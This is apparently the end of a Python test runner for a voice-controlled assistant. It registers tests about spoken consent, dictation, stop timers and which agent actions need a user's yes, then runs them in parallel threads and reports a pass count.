TESTS += (voice_new_documents_need_a_new_yes,)
TESTS += (rename_asks_when_short_or_prefix_word_differs,)
TESTS += (longer_words_replace_a_possible_stop, only_the_latest_stop_timer_counts)
TESTS += (a_replacement_during_playback_check_retires_stop, a_replacement_during_speaker_check_retires_yes)
assert HALF in ("", "paint", "talk", "talk1", "talk2"), HALF
TESTS += (a_page_in_a_usual_window_sends_with_enter,)
TESTS += (a_message_with_other_words_than_his_is_shown_first, a_message_that_speaks_of_a_pull_request_is_shown_first, a_chat_that_is_named_by_its_pull_request_is_shown_first_in_every_app)
TESTS += (a_first_part_never_needs_a_yes, a_project_of_t3_code_that_he_did_not_name_is_shown_first)
TESTS += (a_message_that_a_model_wrote_is_shown_whole_first, an_agent_deletes_only_what_he_says_now)
TESTS += (hermes_shows_the_folder_and_message_even_for_a_direct_request, hosted_hermes_shows_the_project_and_folder)
TESTS += (a_hermes_follow_up_shows_the_host_and_project, a_guest_cannot_answer_in_hermes_or_t3_code)
TESTS += (dictation_opens_once, dictation_passed_on_in_pieces, dictation_cannot_answer)
TESTS += (speech_noticed_while_checking_a_yes, a_long_warning_in_a_coloured_target_is_heeded, a_file_goes_only_where_he_agreed,)
TESTS += (words_for_omp_and_tern_go_out_unasked_only_when_they_are_his, a_guest_cannot_answer_in_a_terminal_agent)
TESTS += (the_corners_are_no_yes_to_a_building, list_edits_ask_while_sharing, an_order_for_his_list_counts_once,)
TESTS += (only_the_latest_stop_timer_counts_during_a_first_part, dictation_and_a_withheld_final_retire_an_early_stop)
TESTS += (a_pause_is_not_a_final_yes,)
TESTS += (the_whole_answer_survives_a_pause,)
TESTS += (a_project_yes_is_for_one_waiting_question, a_project_reply_waits_for_a_clear_yes)
TESTS += (a_tk_menu_waits_for_his_spoken_yes,)
TESTS += (a_spent_turn_without_a_final_does_not_take_the_next_request, a_spent_turn_keeps_a_real_continuation, a_visible_result_retires_the_earlier_answer)
TESTS += (a_spent_command_can_be_spoken_again, an_undo_from_before_puts_no_file_back)
TESTS += (live_feedback_is_not_a_job, live_feedback_without_a_local_preview, offline_steering_does_not_widen_consent, new_command_takes_the_hands)
TESTS += (steering_replay_keeps_only_the_new_command, a_final_hint_belongs_only_to_the_task_that_heard_it)
TESTS += (switch_during_a_slow_answer, live_switches_and_side_commands)
TESTS += (pace_and_a_constraint_in_one_breath,)
TESTS += (punctuation_only_final_finishes_its_own_direction, stop_playing_the_active_game)
TESTS += (a_game_stop_needs_its_whole_turn,)
TESTS += (joined_advice_outlives_the_first_preview, what_he_took_back_before_takes_nothing_else)
TESTS += (files_he_wants_left_alone_are_asked_about,)
TESTS = [f for f in TESTS if not HALF or ("Paint" in f.__code__.co_names) == (HALF == "paint")]
TESTS = TESTS[int(HALF[-1]) - 1::2] if HALF[-1:].isdigit() else TESTS         # talk1 and talk2: every other one of them, because all of them together take longer than one test may
if __name__ == "__main__":
    # Timers can fail after the test that started them already passed.
    previous_hook, died = threading.excepthook, threading.Event()
    def thread_failed(error):
        if error.exc_type is not SystemExit:
            print(f"FAIL {error.thread.name}: {error.exc_value!r}", flush=True)
            died.set()
        previous_hook(error)

    threading.excepthook = thread_failed
    try:
        # Each correction test already starts a group of calls against a real clock.
        # Keep those groups separate from the other timed voice calls.
        parallel = tuple(f for f in CALLS if f not in (new_order_ends_the_old_one, order_without_a_cancel_waits_its_turn))
        side = [threading.Thread(target=lambda f=f: came.update({f: f()}), daemon=True) for f in parallel if f in TESTS]
        for t in side: t.start()
        for t in side: t.join(90)         # mostly waiting, so side by side
        for f in TESTS:
            if died.is_set(): sys.exit(1)
            ok = came.get(f) if f in parallel else f(); bad += not ok; print("PASS" if ok else "FAIL", f.__name__)
    finally:
        threading.excepthook = previous_hook
    if died.is_set(): sys.exit(1)
    print(f"{len(TESTS) - bad}/{len(TESTS)}"); sys.exit(bool(bad))
